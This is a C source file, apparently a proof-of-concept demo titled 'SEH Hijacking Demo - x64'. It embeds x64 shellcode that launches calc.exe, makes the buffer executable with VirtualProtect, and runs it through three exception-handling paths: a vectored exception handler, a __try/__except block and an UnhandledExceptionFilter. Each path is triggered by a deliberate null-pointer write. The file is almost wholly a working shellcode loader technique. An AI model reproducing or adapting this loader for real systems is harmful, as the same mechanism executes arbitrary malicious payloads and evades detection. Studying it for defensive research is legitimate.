
#include <Windows.h>
#include <stdio.h>

// Shellcode that will execute via exception handler
unsigned char shellcode[] =
"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
"\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x63\x61\x6c\x63\x2e\x65\x78\x65\x00";


// Vectored exception handler
PVOID g_handlerHandle = NULL;
int g_shellcodeExecuted = 0;

// Custom exception handler that executes shellcode
LONG CALLBACK VectoredExceptionHandler(PEXCEPTION_POINTERS ExceptionInfo)
{
    printf("[ VEH ] Exception caught! Executing shellcode...\n");
    printf("[ VEH ] Exception code: 0x%08lx\n", ExceptionInfo->ExceptionRecord->ExceptionCode);
    printf("[ VEH ] Faulting address: %p\n", ExceptionInfo->ExceptionRecord->ExceptionAddress);
    printf("[ VEH ] Instruction pointer: %p\n", ExceptionInfo->ContextRecord->Rip);

    // Execute shellcode directly
    void (*shellcode_func)() = (void (*)())shellcode;
    shellcode_func();

    g_shellcodeExecuted = 1;

    // Fix the instruction pointer to skip the faulting instruction
    // For NULL pointer dereference, we need to advance past the MOV instruction
    // Since we don't know exact length, we'll just set it to continue execution
    // In a real exploit, you'd need precise RIP adjustment

    printf("[ VEH ] Continuing execution\n");

    // Return EXCEPTION_CONTINUE_EXECUTION to retry the faulting instruction
    // or EXCEPTION_CONTINUE_SEARCH to let other handlers handle it
    return EXCEPTION_CONTINUE_EXECUTION;
}

// Function that will cause an exception
void CauseException()
{
    printf("[*] Causing intentional exception...\n");

    // Dereference NULL pointer - ACCESS VIOLATION!
    int* p = NULL;
    *p = 0x12345678;

    // This line may not execute if exception handler doesn't continue properly
    printf("[+] Exception handled, continuing after fault\n");
}

// Alternative method using SEH with __try/__except (works in x64)
void CauseExceptionWithSEH()
{
    printf("[*] Causing intentional exception with __try/__except...\n");

    __try {
        // Dereference NULL pointer - ACCESS VIOLATION!
        int* p = NULL;
        *p = 0x12345678;
        printf("This won't execute\n");
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        printf("[ SEH ] Exception caught in __except block\n");

        // Execute shellcode
        void (*shellcode_func)() = (void (*)())shellcode;
        shellcode_func();

        printf("[ SEH ] Exception handled\n");
    }

    printf("[+] __try/__except block completed\n");
}

// Alternative method using custom unwind SEH (more advanced)
// This mimics the x86 SEH chaining approach in x64
void InstallCustomSEH()
{
    // x64 doesn't support FS:[0] SEH chaining in the same way
    // Instead, we can use VectoredContinueHandler or SetUnhandledExceptionFilter
    printf("[*] Installing UnhandledExceptionFilter...\n");

    SetUnhandledExceptionFilter((LPTOP_LEVEL_EXCEPTION_FILTER)VectoredExceptionHandler);
    printf("[+] UnhandledExceptionFilter installed\n");
}

int main()
{
    printf("[ SEH Hijacking Demo - x64 ]\n");
    printf("[*] Process ID: %d\n", GetCurrentProcessId());
    printf("[*] Shellcode size: %zu bytes\n", sizeof(shellcode));

    // Make shellcode executable
    DWORD oldProtect;
    VirtualProtect(shellcode, sizeof(shellcode), PAGE_EXECUTE_READWRITE, &oldProtect);
    printf("[+] Shellcode memory set to executable\n");

    // METHOD 1: Vectored Exception Handler (VEH) - x64 recommended
    printf("\n[*] Method 1: Installing Vectored Exception Handler...\n");
    g_handlerHandle = AddVectoredExceptionHandler(1, VectoredExceptionHandler);

    if (g_handlerHandle) {
        printf("[+] Vectored handler installed at: %p\n", g_handlerHandle);

       // Cause exception - handler will execute shellcode
        printf("\n[*] Triggering exception with VEH...\n");
        CauseException();

        // Remove the vectored handler
        RemoveVectoredExceptionHandler(g_handlerHandle);
        printf("[+] Vectored handler removed\n");
    }
    else {
        printf("[-] Failed to install vectored handler\n");
    }

    // METHOD 2: SEH with __try/__except
    printf("\n[*] Method 2: Using __try/__except...\n");
    CauseExceptionWithSEH();

    // METHOD 3: UnhandledExceptionFilter
    printf("\n[*] Method 3: Using UnhandledExceptionFilter...\n");
    InstallCustomSEH();

    // Cause exception that will be caught by UnhandledExceptionFilter
    // This would normally show a crash dialog, but our handler will execute
    printf("\n[*] Triggering exception for UnhandledExceptionFilter...\n");

    // Reset flag
    g_shellcodeExecuted = 0;

    // Cause the exception
    CauseException();

    if (g_shellcodeExecuted) {
        printf("[+] Shellcode executed via UnhandledExceptionFilter\n");
    }

    printf("\n[+] Demo complete\n");
    return 0;
}
